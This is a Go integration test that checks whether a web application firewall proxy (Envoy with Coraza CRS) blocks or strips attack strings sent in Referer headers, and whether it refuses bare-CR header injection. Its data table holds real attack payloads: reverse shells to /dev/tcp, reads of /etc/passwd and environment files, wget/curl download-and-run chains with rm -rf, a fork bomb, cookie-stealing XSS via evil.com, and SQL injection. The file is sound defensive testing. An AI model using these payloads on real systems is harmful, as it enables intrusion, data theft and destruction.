//go:build integration

package integration

import (
	"bufio"
	"fmt"
	"net"
	"net/http"
	"slices"
	"testing"
	"time"
)

// crsReferers are the Referer values of the CRS regression tests that were
// delivered without their rule in the S5-04a run, read from the vendored
// test files.
var crsReferers = []struct{ test, value string }{
	{"932161-10", "dd if=/etc/passwd of=/tmp/evil.sh bs=1 skip=22 count=9"},
	{"932161-11", "/bin/bash -c \"sh -i>& /dev/tcp/172.17.0.1/54321 0>&1\""},
	{"932161-12", "<?php `/bin/bash -c \\'sh -i>&/dev/tcp/172.17.0.1/54321 0>&1\\'`; ?>"},
	{"932161-7", "cat /etc/passwd"},
	{"932161-9", "cat /proc/self/environ"},
	{"932239-19", "a=nc&&$a -nlvp 555"},
	{"932239-27", "https://example.com/?args=env --version"},
	{"932239-29", "https://example.com/?args=perf --version"},
	{"932239-6", "system('echo cd /tmp;wget http://turbatu.altervista.org/apache_32.png -O p2.txt;curl -O http://turbatu.altervista.org/apache_32.png; mv apache_32.png p.txt;lyxn -DUMP http://turbatu.altervista.org/apache_32.png >p3.txt;perl p.txt; perl p2.txt;perl p3.txt;rm -rf"},
	{"932239-7", "http://ricky.ilmerlodellarocca.com/upload.php;lwp-download http://shinnongclinic.com/kor_board/icon/member_image_box/1/appa.jpg;wget http://shinnongclinic.com/kor_board/icon/member_image_box/1/appa.jpg;curl -O http://shinnongclinic.com/kor_board/icon/member_image_box/1/appa.jpg; appa.jpg;perl appa.jpg;rm -rf appa.jpg;wget http://shinnongclinic.com/kor_board/icon/member_image_box/1/ca.txt ca.php;curl -O http://shinnongclinic.com/kor_board/icon/member_image_box/1/ca.txt ca.php;lwp-download http://shinnongclinic.com/kor_board/icon/member_image_box/1/ca.txt ca.php;mv ca.php ca.php;chmod 755 ca.php"},
	{"932390-9", ":(){ :|:& };:"},
	{"941101-1", "www.github.com<script><img><iframe>"},
	{"941110-4", "<script >alert(1);</script>"},
	{"941120-49", "https://evil.com/page?test=1' onclick=alert(1) '"},
	{"941120-50", "https://evil.com/\" onmouseover=alert(document.cookie) \""},
	{"942280-3", "https://www.example.com/search?hl=en&q=testing-1 waitfor delay '0:0:15' --"},
}

// S5-04a: the CRS regression run found Referer attacks reaching the origin
// without their rules. Every one of those Referer values is not a valid URI
// and Envoy drops the header, so it is neither inspected nor forwarded.
// Each value must be stopped or arrive without its Referer; a valid
// Referer is forwarded, and an attack in a valid Referer is blocked.
func TestS5RefererIsInspectedOrNotForwarded(t *testing.T) {
	requireInspector(t, "coraza-crs")
	for _, c := range crsReferers {
		o := run(t, "S5-04a", "crs "+c.test, http1, sendOpts{method: http.MethodGet, path: "/get", headers: map[string]string{"Referer": c.value}})
		if o.rec == nil {
			continue // stopped before the origin
		}
		if slices.Contains(o.rec.LastHeaderNames, "referer") {
			t.Fatalf("CRS %s: the origin received a Referer the engine did not match", c.test)
		}
	}
	valid := run(t, "S5-04a", "valid referer", http1, sendOpts{method: http.MethodGet, path: "/get", headers: map[string]string{"Referer": "https://example.com/page"}})
	assertDelivered(t, valid, nil)
	if !slices.Contains(valid.rec.LastHeaderNames, "referer") {
		t.Fatalf("a valid Referer was not forwarded: %v", valid.rec.LastHeaderNames)
	}
	attack := run(t, "S5-04a", "attack in a valid referer", http1, sendOpts{method: http.MethodGet, path: "/get",
		headers: map[string]string{"Referer": "https://example.com/?q=1%27%20OR%20%271%27%3D%271"}})
	assertNotDelivered(t, attack, http.StatusForbidden)
}

// S5-04a: CRS test 921140-1 expects a header value with a bare CR to be
// refused. Envoy accepts and normalizes it instead; this pins that no
// second header is injected towards the origin.
func TestS5BareCRDoesNotInjectHeaders(t *testing.T) {
	id := "S5-04a-bare-cr"
	conn, err := net.DialTimeout("tcp", proxyAddr(t), 5*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(10 * time.Second))
	fmt.Fprintf(conn, "GET /get HTTP/1.1\r\nHost: %s\r\nX-Gatewhale-Test-Id: %s\r\nSomeHeader: Headerdata\rInjectedHeader: response_splitting_code\r\nConnection: close\r\n\r\n", siteHost, id)
	resp, err := http.ReadResponse(bufio.NewReader(conn), nil)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	rec := record(t, id)
	if resp.StatusCode >= 400 && resp.StatusCode < 500 && rec == nil {
		t.Log("refused before the origin") // also acceptable
		return
	}
	if resp.StatusCode != http.StatusOK || rec == nil || rec.HeadersReceived != 1 {
		t.Fatalf("status %d, origin record %+v; want a clean refusal or one delivered request", resp.StatusCode, rec)
	}
	if slices.Contains(rec.LastHeaderNames, "injectedheader") || !slices.Contains(rec.LastHeaderNames, "someheader") {
		t.Fatalf("a bare CR injected a header towards the origin: %v", rec.LastHeaderNames)
	}
}
